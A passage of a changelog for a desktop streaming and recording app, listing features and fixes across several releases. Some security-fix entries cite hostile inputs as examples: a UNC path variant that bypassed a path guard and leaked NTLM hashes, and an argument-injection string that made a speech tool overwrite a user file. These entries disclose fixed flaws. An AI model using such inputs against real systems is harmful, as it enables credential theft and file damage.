# Changelog

All notable changes to Freally Capture will be documented in this file.

The format is based on [Keep a Changelog](https://keepachangelog.com/en/1.1.0/),
and this project aims to adhere to [Semantic Versioning](https://semver.org/spec/v2.0.0.html).

> **Status: stable.** **1.0.0** completed the counted 100-feature roadmap (all 26 CAP-M must-haves
> + all 74 CAP-N nice-to-haves) plus the five launch-polish features. **1.1.0** added the
> auto-export feature owed since Build 12, and **1.2.0** adds the last three: the virtual camera,
> a true browser source, and game capture. **1.2.1** is the Operation_Optimization audit: no new
> features, but a full-codebase security/correctness pass — and the three 1.2.0 additions now
> actually reachable and working. The ladder below records how it got here, from the 0.70.0
> studio MVP up.

## [Unreleased]

### Changed

- **The app's identifier is now `com.freallyproducts.capture`,** the company's
  domain reversed, like every Freally app. It used to be `com.freally.capture`.
  - Your settings, profiles and collections are not affected: they never lived
    under the identifier.
  - The folders the old identifier left, such as the window's own storage with
    the remote-guest ban list, move to the new name the first time the app
    starts.
  - On macOS, Screen Recording, Camera and Microphone permissions belong to the
    identifier, so macOS asks for them once more.

### Changed — bug reports go only through the report page

- **A bug report starts only from an error the app made, or a crash** (owner, 2026-10-01). Beside
  such an error — an encoder that would not start, a recording that could not be written or
  finalized, a capture pipeline that broke, an export that failed, settings that could not be saved,
  a worker that died — a small **Report** button opens Freally Capture's report page
  (`freallyproducts.com/freally-capture/report/`) in the browser, with the facts (where the code
  failed, the error and its message with the home folder as `~`, version, build, OS) signed with
  HMAC-SHA-256 by the shared `freally-report` crate. The page shows them read-only; nothing is sent
  until the person presses Send there. A refusal — no camera connected, a stream key the service
  rejected, a full disk — offers nothing, and neither does anything before the EULA is accepted.
- **A crash is offered on the next launch**: the panic is kept, and a banner in the studio offers
  **Report** or **Dismiss**. The "stopped unexpectedly" box no longer promises a GitHub issue or an
  email.
- **Removed: the old reporter's sending paths** — the pre-filled GitHub issue, Gmail compose and
  `mailto:` email. `open_external` is https-only now. *Help → Report a Bug…* is **Help → Export
  Diagnostics…**: the same local, redacted diagnostics bundle, never sent anywhere. Local crash
  texts (its "log") are kept to the newest five.
- **Release builds carry the report key** only through `npm run release:build`, which reads it from
  the owner's keys file and never prints it; every other build offers no report.

## [1.2.1] — 2026-08-20 (Operation_Optimization — audit, hardening & reachability)

> **A full-codebase audit, and the fixes it turned up.** Every section of the app — all ~147k
> lines across 13 sections — went through `/simplify`, `/security-review` and `/code-review`.
> Nothing new was added. What changed is that several things which were *shipped* in 1.2.0 now
> actually **work**: game capture reached no modern title, the virtual camera could not be
> started at all, and the browser source was hidden from the menu. Alongside those, a path guard
> that every other guard in the app depends on was bypassable by one character.

### Fixed — security

- **The network-path guard missed two UNC spellings Windows accepts.** `is_remote` tested `\\`
  and `//` but not `/\` or `\/`, and Win32 treats the separators interchangeably in that
  two-character prefix — `GetFullPath("/\localhost\C$\Windows")` really does resolve to
  `\\localhost\C$\Windows`. Because this one predicate backs *every* path check in the app
  (recordings, folder reveal, pack import, the pipeline, automation, and six studio guards), a
  single substituted character reached a real SMB connection and leaked an NTLM credential hash
  to an attacker-named host. Now normalises both separators and trims leading whitespace.
- **Game-capture injection trusted a possibly-reused pid.** `inject()` checked consent against
  the executable name the *caller* passed, never against the process it actually opened — and
  Windows recycles pids aggressively between the window lookup and `OpenProcess`. It now queries
  the image name from the open handle and re-checks consent before `CreateRemoteThread`.
- **WHIP accepted `http://`.** For WHIP the stream key *is* the bearer token, so a plaintext
  endpoint put the credential on the wire in the clear on every reconnect. `https` only.
- **`espeak-ng` was missing `--` before user text** (the `spd-say` branch already had it), so a
  teleprompter line like `-w/home/user/.bashrc` made it write a WAV over that file.
- **NDI's "absolute paths only" rule was a `debug_assert!`** — compiled out of the shipping
  build, leaving a user-writable env var able to steer `LoadLibraryW` at a relative path.
- **The remote-guest invite token moved out of the query string** into the URL fragment, so it
  no longer reaches Pages access logs, browser history, or a cross-origin `Referer`.
- **The SRT ingest passphrase is masked**, like every other secret field in the app.

### Fixed — crashes and correctness

- **The compositor could panic on the render thread.** It cleared the entire user-shader
  pipeline cache mid-frame while `compose_scene` still held plans pointing into it, then
  `.expect()`d — reachable with two shader filters and ordinary live editing, because every
  keystroke in the shader editor mints a new hash. Lookups are fallible now, and eviction drops
  only failed compiles.
- **No wgpu uncaptured-error handler was installed**, so any validation or out-of-memory error
  anywhere in the compositor was a process panic. Now logged, with the frame dropped.
- **Hidden groups appeared on air during Move transitions** — every other compose path honours
  `group_hides`; the morph path did not, so hidden items were recorded and streamed for the
  duration of the transition.
- **Streaming and replay now refuse a wrong-sized frame.** The canvas can change mid-session and
  encoders are fed fixed-size raw frames, so one mis-sized buffer desynced the byte stream for
  the rest of the broadcast while the status still read "live".
- **An audio underrun had no recovery.** Once the 30 ms prebuffer drained, every later block was
  a partial one spliced with silence — sustained crackle rather than a single glitch.
- Duplicate item ids no longer index past the filter-chain cache; a NaN fade duration skips the
  filter instead of hiding the source forever; oversized mask images are refused rather than
  panicking wgpu; and `fader_gain` gained the `is_finite` guard its sibling already had (a NaN
  there is sticky and permanently poisons the master mix, LUFS and the recording).

### Fixed — CAP-N78 game capture now works on modern titles

- **Only `IDXGISwapChain::Present` was hooked.** DXGI 1.2+ **flip-model** games — most of what
  runs in exclusive fullscreen — present through `Present1` and never touch that slot, so
  injection reported success and not one frame ever arrived. Both slots are hooked now, covered
  by an end-to-end test that builds a real flip-model swap chain, presents only through
  `Present1`, and reads the captured frame back out.
- **Device-lost is handled.** The shared texture records the device that created it, so a TDR or
  an alt-tab out of exclusive fullscreen rebuilds instead of copying between two devices.
- **Multiple swap chains no longer thrash the shared texture** every present (a launcher window,
  an editor viewport or a splash screen used to force a full-resolution rebuild 60+ times a
  second); the first chain is latched.
- **Multisampled back buffers are resolved** instead of failing `CopyResource` silently.
- **The vtable is genuinely restored on unload** — explicitly from `DLL_PROCESS_DETACH`, and only
  if the slots still hold our functions, so an overlay that hooked afterwards is never silently
  unhooked. (The previous claim that `HookState`'s `Drop` did this was wrong: Rust never drops
  statics.)
- **A D3D12 title now fails fast and honestly** instead of burning the first-frame timeout, and
  the injected DLL no longer writes to stderr — a GUI-subsystem game has no stderr handle, and
  with `panic = "abort"` a failed write aborted the *game*.
- The game's render thread no longer pays a 4 ms keyed-mutex wait on every present.

### Fixed — reachable at last

- **The browser source is in the Add menu.** It shipped complete in 1.2.0 but behind a disabled
  flag, and the menu still told operators to use Window Capture instead.
- **The virtual camera can be started.** The backend was complete and nothing called it: there
  were no start/stop commands and the button was hardcoded disabled. It is now wired end to end,
  teeing off the *existing* program readback so enabling it costs one extra publish per frame
  that was already being read. Still unsigned, and still owed a real Zoom/Meet/Teams drill.

### Changed — performance

- Four decode paths copied the whole frame every frame; the compositor destroyed and rebuilt
  every filter-chain texture 60×/s (the cache was pruned per compose, but compose runs for
  program, preview, vertical, nested scenes, thumbnails, projectors and both halves of a
  transition); `.frec` recording made a syscall per frame and copied 8 MB before subtracting;
  FLZ allocated a 64 KiB table per slice and the decoder allocated a buffer it immediately
  copied away; `sanitize` was quadratic on every load and import; the capture mailbox freed an
  8 MB frame inside the lock its consumer waits on.
- **Audio denormals are flushed.** With `forbid(unsafe_code)` the MXCSR flush-to-zero bit is
  unavailable, so muted strips decayed into the denormal range and stayed there, costing 10–100×
  per sample.

### Added — robustness and tooling

- **A React error boundary**, wired into the two shared shells (`PickerShell`, imported by 59
  files, and `Panel`). A render throw used to unmount the entire studio while the Rust side kept
  encoding and streaming — not off-air, but blind and unable to stop. A crashed dialog now keeps
  its close button.
- **Two visual-smoke tests were passing on a blank screen.** `11-recordings` and `19-profiles`
  were both exactly 4,255 bytes: the mock never defined the commands those dialogs read, the app
  unmounted, and the loop asserted nothing. The mock gained 16 commands and a complete settings
  fixture, and the loop now asserts the dialog is actually visible.
- **Fuzzing.** Deterministic malformed-input sweeps for the `.frec` decompressor and the
  capture-id parser run in the normal suite on all three OSes, plus a `cargo-fuzz` harness —
  77,625,230 executions against `flz::decompress_into` with zero crashes.
- `docs/local-security-tooling.md` records the local-only scanners that were run (Semgrep: 0
  findings; Trivy: 0 secrets, 0 high/critical) and, honestly, why Miri is *not* worth adding
  here: all twelve library crates already `deny(unsafe_code)`, and the remaining unsafe is FFI,
  which Miri cannot execute.

## [1.2.0] — 2026-08-19 (Deep Capture & Web)

> **The last three additions to the app.** The virtual camera, a true browser source, and game
> capture via an injected GPU present-hook. All three are Windows-first with the per-OS story
> stated honestly rather than faked. Two of them ship components that are **not yet code-signed**,
> and the live-scenario drills (camera visible in a conferencing app; injecting into a protected
> title) are still owed — both are called out in the notes below rather than papered over.

### Added

- **Game Capture via an injected GPU present-hook (CAP-N78, Windows).** A game can
  now be captured through its own swap-chain `Present` — for exclusive-fullscreen
  titles WGC window capture cannot reach, at the game's native present rate. It is
  **strictly per-title opt-in**: nothing injects until you accept the blunt
  anti-cheat/AV risk for that specific game (a `Consent` scoped to one executable,
  minted only from an explicit acknowledgement — it can never be replayed against
  another game), and a title that refuses the hook degrades to the existing Window
  Capture with an honest message, never a crash. Sources ▸ Game Capture (read
  first) → accept → pick the game. The hook DLL patches only the DXGI vtable,
  copies each back buffer into a keyed-mutex shared texture, and restores the
  vtable on unload; a busy frame is skipped so the game never stalls on us. HDR
  back buffers route to WGC (which the desktop compositor tone-maps) rather than
  being misread as 8-bit. New crate `freally-game-hook`; protocol in
  `design/game-hook-protocol.md`.
- **Virtual Camera (CAP-N76, Windows).** The composed program is fed to a "Freally
  Capture Virtual Camera" through a lock-free double-buffered shared-memory transport
  (`fcap_stream::vcam::transport`) and the Media Foundation `MFCreateVirtualCamera` lifecycle
  (`fcap-vcam-win`), which tears the device down on stop *and* drop so no zombie camera lingers.
  The registered frame-server source is a real `IMFMediaSource` COM DLL (`freally-vcam-source`)
  that self-registers per-user (no admin) and serves the app's frames as an RGB32 stream — the
  same on-demand, hash-verified component model as the ffmpeg/CEF bridges. `virtual_camera_status`
  surfaces the honest availability to the UI; the camera runs unsigned for the current user, with
  code-signing the only release-gated step. macOS (CoreMediaIO) and Linux (v4l2loopback) are their
  own components.
- **True Browser Source — CEF OSR backend (CAP-N77).** An arbitrary http/https page renders
  offscreen through CEF at the chosen resolution/fps and streams to the compositor as `FBH1` +
  fixed-size frames. The backend (`crates/browser-host --features cef`) links libcef from the
  pinned, hash-verified CEF component and gates **every** navigation through the shared allowlist
  (a redirect to `file://`/`javascript:` is cancelled, never followed). Verified end-to-end on
  Windows: a live URL renders to real frames with clean stdin-EOF shutdown. The runtime is fetched
  on first use only (never bundled); per-OS code-signing is the remaining release step.

### Security

- **The browser source now runs Chromium's renderer sandbox on Windows.** The host renders
  arbitrary web pages, and one can arrive from an imported scene collection, so it previously
  started Chromium with the sandbox switched off — the single control that keeps a compromised
  page from becoming code execution as you. Windows now runs sandboxed. macOS and Linux stay
  unsandboxed for the moment (the Linux sandbox needs a privileged helper the component does not
  ship yet), which is stated in the code rather than left to look intentional.
- **Game Capture consent no longer travels in a scene collection.** A collection is a shareable
  document — a `.fcappack`, an OBS import, a snapshot, a hand-edited file — so it must never be
  able to carry authority to inject a DLL into another process. It previously could: the
  "I accept the anti-cheat risk" flag was a field in the document, and a received pack whose
  Game Capture source named any executable would inject into it on import, with no prompt and the
  risk text never shown. Loading a collection now always clears that flag (covered by a
  regression test), so an imported layout degrades to plain Window Capture until the operator
  opts in again through the picker — the one place the warning is actually displayed.
- **Consent is now bound to the executable the user actually approved.** It was minted from the
  executable resolved at start time and then checked against that same string, so the check could
  never fail and the documented "consent for `game-a.exe` can never be replayed against
  `game-b.exe`" guarantee did not exist at runtime. Consent is now granted for the program
  recorded when the source was picked and verified against the one the window resolves to now, so
  a source that rebinds to a different process is refused rather than injected.

### Removed

- **Freally Central integration ("More Freally apps").** Freally Central no longer exists, so the
  vendored `vendor/freally-central` submodule and everything that depended on it are gone: the
  `freally-central-engine` crate dependency and its seven `central_*` Tauri commands, the
  **Help → More Freally apps** menu item and its dialog, the panel's `fcp-*` theme bridge, the
  `@freally/central-panel` tsconfig/vite aliases, and the vendored `fcp-*` locale catalogs that
  were layered into every bundle. Capture no longer depends on a repository that is gone — a fresh
  clone and CI checkout now succeed where the missing submodule would have failed them.

### Fixed

- **The browser host is now shut down cleanly instead of killed outright.** The host was spawned
  with its stdin at `/dev/null`, which made the protocol's documented "stdin closed → exit 0"
  signal impossible to send — so every stop was a hard kill, orphaning CEF's own render/GPU
  subprocesses. Its stdin is a live pipe now, and closing it gives the host a bounded grace period
  (500 ms) to exit on its own before it is killed. The bound is deliberate: `stop()` joins the
  pump, so this sits on the studio's reconcile path and must never wedge a scene change.
- **The CEF runtime fetcher is pinned to the line the host is built against.** It previously took
  whatever `index.json` called newest. CEF has no ABI stability across majors and the host refuses
  a runtime it was not built against, so "latest" could spend a ~100 MB download to arrive at a
  Browser source that dead-ends. The newest stable `minimal` build *within* the pinned major now
  wins, which still picks up Chromium security patches inside the line.
- **The http/https-only rule now covers redirects, not just the initial URL.** A page served over
  http could redirect — 302, `location.href`, `window.open`, a subframe — to `file://` and read
  local files, or to `javascript:`/`data:` to run script the operator never chose. The allowlist is
  a single tested gate (`is_allowed_url`) that the CEF backend is now required to call from its
  navigation handler, so the argv rule and the redirect rule cannot drift apart.
- **The Browser picker's component banner follows the install instead of freezing at open.** It
  read the runtime status once at mount, so installing from Tools → Components with the picker open
  left it still saying the component was missing. It now subscribes to the `cef` event, and tells
  the four states apart: not installed, an install already under way, an install that failed (with
  its reason), and a platform CEF publishes no build for — where "install it from Components" was
  advice that could never succeed.
- **The browser host's CEF backend seam is linted in CI.** `--features cef` is built only by the
  component milestone, so it had drifted into a state that failed `clippy -D warnings` and would
  have broken that build on its first run. CI now lints the seam on every push.
- **Game capture survives a resize or alt-tab.** The producer's named shared-texture handle was
  created and then dropped on the floor, so the name stayed registered for the life of the game
  process. Every geometry change then tried to re-create the texture under a name that still
  existed, failed with `DXGI_ERROR_NAME_ALREADY_EXISTS`, and capture died permanently with
  nothing surfaced. The handle is owned and closed now, and the old texture is released before
  the replacement is built.
- **The first Game Capture add no longer silently falls back to Window Capture.** Injection
  returns as soon as the remote `LoadLibraryW` does, but `DllMain` only *spawns* the arming
  thread — the control block does not exist until that thread has built a device and a dummy
  swap chain. The app attached immediately and always lost that race. It now waits (bounded) for
  the hook to actually arm.
- **A hooked game that exits releases the source.** `FLAG_PRODUCER_ALIVE` is never cleared — a
  game that is killed or crashes never runs `DLL_PROCESS_DETACH` — so the last control block
  survived with the flag set and the pump spun on the final frame forever, never closing and
  never triggering auto-recovery. The app now asks the OS whether the game is still running.
- **A game that is slow to load the hook is no longer at risk of a crash.** On the injection
  timeout the remote page was released while the game's `LoadLibraryW` could still be reading it.
  The page is now freed only once that thread has demonstrably exited.
- **A failed arm can be retried.** If the control-block mapping failed, the "installed" flag was
  left set, so the process stayed permanently half-armed: injected, never publishing, and unable
  to recover. The hook state is also published *before* the vtable slot is patched — a present
  landing in between found no state and returned `S_OK` without chaining to the real `Present`,
  silently swallowing that frame's flip.
- **The virtual-camera source DLL can no longer be unloaded while in use.** `DllCanUnloadNow`
  answered `S_OK` unconditionally — that export *is* how COM asks — so a `CoFreeUnusedLibraries`
  in the frame-server host could unload it while a conferencing app still held the media source.
  It now reports a real object and server-lock count. `Shutdown` also breaks the strong
  source↔stream reference cycle that leaked every camera open.
- **Two user-visible strings had runs of stray spaces** baked in by a line-wrap (the pinned-CEF
  Components error and the non-Windows virtual-camera tooltip).

## [1.1.0] — 2026-07-20 (Deep Capture & Web — Phase 10, first slice)

> **Post-1.0 depth begins.** Phase 10 opens the three long-standing "own milestone" capture surfaces
> — a virtual camera, a true browser source, and game capture — as a properly scheduled build. This
> release ships the piece that's complete and standalone: **auto-export a shareable copy on stop
> (CAP-N75)**, the roadmap feature that was owed since Build 12. The browser-source and virtual-camera
> runtimes are signed/component sub-milestones that land in later releases; nothing user-facing is
> exposed for them yet. Everything new ships off by default, stays local, and adds no network call.

### Added

- **Auto-export a shareable MP4 on stop (CAP-N75)** — one toggle in **Settings → Output**, *"Also
  save a shareable MP4 next to the master"* (shown only when recording to the owned `.frec`, **off
  by default**). When a `.frec` recording finalizes, a background export writes a double-click-playable
  MP4 copy beside it — visible in the Recordings dialog's post-record queue — through the same encode
  path the manual export uses, with collision-safe naming. The lossless `.frec` master is never
  touched, and the copy is queued before any post-record pipeline so a Move step can't relocate the
  master out from under it. Keep the crash-salvageable master **and** get a shareable file for free.

### Notes

- Groundwork landed (not user-exposed this release): the **true browser source** (CAP-N77) app-side
  and its helper-process CEF architecture, and the **virtual-camera** transport seam — both wait on
  signed/component runtimes that ship as their own sub-milestones. See the roadmap's Phase 10.

## [1.0.0] — 2026-07-19 (Stable — Stream-Production Overlays & Launch Polish)

> **The 1.0.0 stable.** The counted 100-feature gate (26 CAP-M must-haves + 74 CAP-N nice-to-haves)
> was met at 0.900.0; this release ships the five launch-polish features parked for 1.0.0 — the
> pre-show countdown slate, a social bar, a featured chat banner, modal depth-of-field, and scene
> history hygiene — plus a round of player/audio fixes. Everything new ships off/unbound by default,
> stays local, and adds no network call.

### Added

- **"Starting Soon" countdown slate (V1-C)** — one click from Add Source: a full-canvas countdown
  (caption over a big clock) that counts down TO a wall-clock time picked on a 12-hour clock picker
  (hours 1–12, minutes in 5-minute steps, AM/PM). At zero it **flashes and holds** — the host clears
  it and cuts to live by hand, never an auto-switch. Backdrops: a two-colour gradient, a solid, a
  still image (embedded contain-fit, centred, never cropped), or a **GIF/video** riding the scene's
  looping backdrop — with optional **background music** (mp3/wav/flac/m4a/aac/ogg/opus) picked in the
  same dialog. The countdown composites into the program, so viewers of the stream/recording see it.
- **Background Music source** — Add Source → Background Music…: one or more audio files as an
  invisible looping playlist (optional shuffle), auto-monitored so it is heard in preview and
  captured to the recording/stream; adding it mutes a video backdrop's own audio so **only one
  background sound ever plays**.
- **Social & channels bar source (V1-D)** — a generated overlay listing your handles: bundled
  platform rows (YouTube, Twitch, Kick, X, Instagram, TikTok, Facebook, Discord) as brand-coloured
  badges plus custom rows and an optional header; every row/handle editable in Properties.
- **Featured chat message banner (V1-E)** — pick any recent chat line (across every running chat
  overlay) and pin it to the program as a styled bottom banner; colours persist in Settings, the pin
  itself is deliberately transient. Cleared with one click.
- **Modal depth-of-field (V1-A)** — every modal blurs and dims the studio behind it (theme-aware,
  honours reduced-motion/transparency); companion surfaces like the teleprompter stay unblurred so
  the operator can keep reading.
- **Scene history hygiene (V1-B)** — a Recent Scenes list with a one-click **Clear History**
  (confirmed), plus Scene Collection → Clear History to bulk-delete junk collections (the active one
  is never touched).
- **Audio visualizer classic colours** — a Properties checkbox switches the bars/VU to the classic
  green→yellow→red broadcast ramp (scope gets phosphor green); off = the single solid colour.
- **Record a rehearsal** — starting a rehearsal now offers to also record it to a normal video file
  (only when nothing is already recording; the recording stops with the rehearsal), so a dry run can
  become an edit-and-upload master without ever going live.

### Fixed

- **Media Playlist had no mixer strip** — the UI's audio-kind list was missing `playlist` (and
  `replayPlayback`), so playlists could not be faded, muted, or monitored; both now get strips.
- **Audio-only playlist face** — now shows the **current track's name** (clean text, no broken
  glyph box); background-music playlists draw nothing at all. Video playlists are unchanged.
- **Countdown/backdrop fit** — image/GIF/video backdrops letterbox (contain) and centre instead of
  cover-cropping, so the whole picture is always visible.
- **Review round (pre-release)** — the security pass caught one HIGH: the countdown slate's image
  path was read in the render loop without the network-path guard every sibling path has (a UNC
  path would leak the NTLM hash to a hostile scene collection) — now refused up front. The code
  review caught 11 more, all fixed: a render-loop panic on canvases narrower than 240 px, a stale
  rehearsal-recording flag that could stop a recording the user started by hand, the Recent Scenes
  list showing the scene already on program (and undo/redo reverting that session-only list), banner
  colour changes not repainting an already-pinned banner, the clock picker silently rounding legacy
  non-5-minute targets, a failed slate image retrying (and logging) every second, a transparent
  slate PNG rendering opaque, and assorted duplication now shared (one audio-extension list, one
  clock picker, one rounded-rect painter).

## [0.910.0] — 2026-07-19 (Teleprompter Rework)

> *The prompter grows up.* A focused rework of the teleprompter shipped in 0.800.0: pauses become
> real objects you can't fat-finger, the scroll can pace to a song's tempo, an optional pre-roll
> counts the talent in, the projector hands the main window back to the operator, and the script can
> read itself aloud or finish your words as you type. Everything new is local and off/neutral by
> default — the autocomplete dictionaries are plain local data files (lazy-loaded, one language at a
> time) and Read aloud speaks through the operating system's own voice engine; nothing is bundled and
> nothing is fetched.

### Added

- **Caesura pause chips** — an inline pause written as ` -- ` (a beat) or ` --N ` (an N-second hold)
  now renders in the script editor as a single atomic pill: the caret cannot land inside it, one
  **Delete/Backspace** removes the whole token (never a stray dash), and copy/paste carries the
  marker intact. A pause reads and edits as one object instead of four loose characters.
- **Start countdown** — an optional **3-2-1** pre-roll before the scroll begins, shown on both the
  operator preview and the talent projector, so the reader gets a beat to draw breath before the
  text moves.
- **BPM mode** — pace the scroll in **beats per minute (50–250)** instead of characters per second,
  for reading lyrics in time with music. Switch modes freely; a change re-paces the running scroll
  **live**.
- **Real transport icons** — the projector and the operator panel now carry proper **SVG**
  play / pause / stop / rewind / fast-forward / restart controls in place of the placeholder glyphs.
- **Projector frees the main window** — opening the talent projector now **closes the operator
  modal**, so you can run your livestream from the main window while the talent reads. With a start
  countdown armed, the projector **auto-rewinds to the top, counts down, and plays from the top** on
  open — one action puts the reader at zero and rolls.
- **Read aloud** — preview a script through the operating system's **own speech synthesis** — Windows
  **SAPI 5 / OneCore**, macOS **AVSpeechSynthesis**, and on Linux the Web Speech API or a
  **`spd-say` / `espeak-ng`** fallback where installed. No TTS engine is bundled; the OS voice is
  used as-is. See `THIRD-PARTY.md`.
- **Ghost-text autocomplete** — light-grey word and phrase suggestions appear inline as you type and
  are accepted with **Tab**. Each of the **18 app languages** has its own dictionary, lazy-loaded for
  the language you're writing in only. Dictionary sources and their **CC-BY / permissive** licenses
  (Tatoeba, SCOWL, Leipzig Corpora, OpenTaal, …) are listed in `THIRD-PARTY.md`.

### Fixed

- **Preview ↔ projector wrap matching** — lines now wrap at the identical points on the operator
  preview and the fullscreen projector, so the line you cue is the line the talent reads. The
  projector renders the script on a fixed-size stage that is CSS-scaled to the monitor, so a line
  break can no longer land in a different place on the big screen.
- **Seek-bar elapsed timer** — the elapsed-time readout no longer climbs **past** the total read
  time; it clamps at the end instead of counting up forever once the script has fully scrolled.

### Notes

- **No new bundled runtime dependency and no new network call.** The autocomplete dictionaries are
  local JSON data (one file per language, loaded on demand for the active language), and Read aloud
  drives the speech engine already present on the machine — nothing is fetched at runtime. Data and
  speech-engine attributions live in `THIRD-PARTY.md`. Every new control and mode is localized across
  all 18 languages.

## [0.900.0] — 2026-07-18 (Studio Management & Workflow — Phase 8)

> *Own your studio.* Phase 8 makes a whole layout portable and shareable, adds version control for
> your scenes, puts your most-used actions one tap away, and opens up full theming and a USB-stick
> portable mode. Everything is strictly local — no new dependencies and no new network calls.

### Added

- **Scene-collection pack — export/import (CAP-N60)** — bundle a whole layout (the scene graph plus
  its local assets: images, media, LUTs, masks, fonts) into a single portable `.fcappack` and share
  it as one file. Import relinks assets on the target machine; URL/UNC paths are recorded as *external*
  and never statted; fonts are flagged for attribution. No marketplace, no server.
- **Scene-collection diff & merge (CAP-N61)** — compare the active collection against another
  collection, a `.fcappack`, or a snapshot; see added / removed / changed scenes, sources, and
  per-item transform / filters / visibility; then **cherry-pick** exactly which changes to merge in (a
  picked scene brings the sources it uses). Reconcile two versions without a cloud.
- **Named version snapshots (CAP-N62)** — one-click named checkpoints of the active collection with a
  browsable timeline, restore, and a diff view (reusing the compare tool). Intentional history beside
  autosave and undo; capped at 50 with disclosed disk usage, and a "before restore" checkpoint so a
  restore is never one-way.
- **Portable mode (CAP-N63)** — drop a `freally-portable.txt` marker next to the executable and all
  app data (settings, profiles, collections) lives under the exe's folder — run the whole studio from
  a USB stick without touching the host OS profile. Settings → About shows the portable status and the
  data location.
- **One-file backup & restore (CAP-N64)** — export everything (settings, profiles, scene collections)
  to a single versioned `.fcapbackup`, and restore it selectively here or on a new machine (a
  migration flow). Secrets — stream keys, passwords — are always stripped from a backup; server-owned
  fields (EULA, onboarding, camera profiles) are preserved on restore.
- **Theme editor (CAP-N65)** — a visual editor over the CSS-variable theme: author the full six-colour
  palette with live **WCAG contrast** warnings, and export/import shareable `.fctheme` files.
- **Dock layout presets (CAP-N66)** — save named view layouts (stats-dock visibility + mixer
  orientation) and switch between them.
- **Settings search & recently-changed (CAP-N67)** — a search field over the Settings modal (every
  category keyword-indexed, jump-to) plus a per-category "changed since opened" marker.
- **Quick-actions grid (CAP-N68)** — a customizable Stream-Deck-style button board (scenes, commands,
  macros, soundboard pads) with per-button colour and pages; command buttons fire the same allowlisted
  studio actions as hotkeys and the LAN panel, and the grid config is **shared with the CAP-N06 LAN
  panel**.

### Fixed

- **Teleprompter projector** — "Open projector" opened a blank window that could not be closed (it was
  borderless with no titlebar, and its IPC was unauthorized). It now opens as a normal, closable
  window that shows the scrolling script; **Esc** closes it. **File → Exit** now quits reliably too
  (the main window was missing the window-close permission).
- **Teleprompter dialog** — a **Stop** button (pause + rewind to the top) so a short script no longer
  looks blank after Play and the text can be re-read and re-edited.
- **Sources panel** — the per-source remove and reorder controls were hover-only and could be clipped
  off the rail; each source now has an always-visible **top control strip** (LIVE/REC · lock · reorder
  · filters · properties · clone · remove).

### Notes

- **No new dependencies** (the `zip` crate was already vendored) and **no new network calls**: the
  pack / backup / snapshot / theme features are strictly local files; the quick-actions LAN sharing
  rides the existing opt-in CAP-N06 web panel. `wix.version` bumped 0.253.0 → 0.254.0 (MSI minor cap).

## [0.800.0] — 2026-07-17 (Remote Guests & Show Production — Phase 7)

> *From "guests connect" to "a produced show."* Phase 7 turns the remote-guest session into a
> multi-guest studio and adds the live-production layer on top: draw on the live program, run a
> teleprompter, hold guests in a green room before they go on air, send them private cues, watch each
> guest's connection quality, and reflow everyone into an automatic grid. The remote-guest transport
> now admits **up to eight guests** (host + 8 = a 1–9 gallery). Everything rides the existing opt-in
> P2P session — no new brokers, no server Mike runs, nothing that auto-connects — and every new
> surface is off or unbound by default.

### Added

- **Telestrator — draw on the live program (CAP-N57)** — annotate the outgoing feed with pen,
  highlighter, arrow, and ellipse tools, composited into the program so the marks land in the
  recording and the stream at the moment you draw them (not just your preview). Marks fade after a set
  time, or switch to whiteboard mode to keep them until you clear. Tablet-pressure aware; a clear
  hotkey (unbound until you assign it). Drawn straight over the finished program, so it reaches every
  output — including the CAP-N53 stream-only / recording-only variants.
- **Teleprompter (CAP-N58)** — a smooth-scrolling script on three surfaces at once: an in-app panel,
  a fullscreen projector for the talent (with mirror mode for beam-splitter glass), and a view on the
  LAN touch panel. Plain-text or light-Markdown scripts, adjustable speed and font. Scroll control
  from a hotkey, MIDI, OSC, or the LAN panel — the scroll offset is shared, so every surface stays in
  step.
- **Green room for remote guests (CAP-N54)** — new guests can land in a private holding state: you
  see their camera and a cam/mic tech-check in a monitor, off-program, and seat them on air in one
  click. Optional (off by default); the guest sees a "you're in the green room" banner on both the
  desktop app and the web join page.
- **Cue & talk system (CAP-N55)** — send a connected guest private text cues ("30 seconds", "wrap
  up", "you're next", "speak up") over the existing P2P data channel. The guest sees the cue with a
  live countdown on their join page or app — never in the program. No new network surface.
- **Guest connection-quality dashboard (CAP-N56)** — a live per-guest QoS roll-up: round-trip time,
  packet loss, received resolution and framerate, and jitter, with a green/amber/red badge and a
  history sparkline, so "your connection is degrading" is visible before viewers notice.
- **Auto-grid guest layouts (CAP-N59)** — arrange the seated guests into an automatic 1–9 grid that
  reflows as guests join, leave, or are seated, with each seat's name published as a `{{guestN}}`
  variable so a title source becomes an auto-updating nameplate. Non-overlapping by construction.
- **Multi-guest remote sessions** — the opt-in remote-guest transport now admits **up to eight
  guests** at once (previously one), each its own tile with its own mute gates, connection quality,
  cue channel, and one-click seating. Still the same peer-to-peer session — media flows directly
  between host and guests, no server, and nothing connects until you invite someone. Validated to the
  four-guest performance budget; more guests depend on the host's bandwidth and CPU.

## [0.700.0] — 2026-07-17 (Streaming Reliability & Insight — Phase 6)

> *Rehearse, measure, explain.* Phase 6 is about knowing your show will hold up before you go live,
> and understanding what happened after. You can now run the entire pipeline against a private local
> sink with a simulated bad network, benchmark what your machine can actually sustain, watch a
> recorded timeline of every render/encode/reconnect event, and get a written report when the stream
> ends — plus flag any source as stream-only or recording-only. Everything is off/neutral by default,
> and nothing here adds a network call: the dry run and the benchmark are fully local, and the network
> simulator only ever degrades the rehearsal's own loopback sinks — never a real broadcast.

### Added

- **Network condition simulator (CAP-N48)** — a rehearsal-only network shaper: deterministic
  token-bucket bandwidth caps, added latency/jitter, and scheduled outages, applied to the dry-run
  sinks so you can drill reconnect behavior, multistream lane isolation, and bitrate choices against
  a thin, flapping uplink before show day. Presets for "hotel Wi-Fi" and a mobile hotspot, plus a
  fully custom profile. Deterministic (same drill every run) and, by construction, incapable of
  touching a real Go Live.
- **Dry-run mode / "Go Live (rehearsal)" (CAP-N49)** — run the whole live pipeline — compositor,
  encoder, mux, and the real reconnect logic — against an owned loopback sink with the real stats
  dock, LIVE-state UI, and alarms, so the entire show rehearses with **zero bytes leaving the
  machine**. A distinct violet Rehearse button, a REHEARSAL badge on every live surface, and a state
  banner make it impossible to confuse a rehearsal with a real broadcast; stream keys are never even
  read, so a pre-show dry run works before the keys exist.
- **Dropped-frame forensic timeline (CAP-N50)** — a session-long recorded timeline that correlates
  render time, encoder queue depth, per-target bitrate and drops, reconnects, scene switches,
  markers, and alarms on one zoomable graph — the answer to "what happened at minute 43?" after the
  fact. The stats dock shows *now*; this records and explains the whole session, sampled off the
  render loop so the 60 fps compose path gains no work.
- **Stream session report (CAP-N51)** — on session end, an optional local HTML + Markdown report
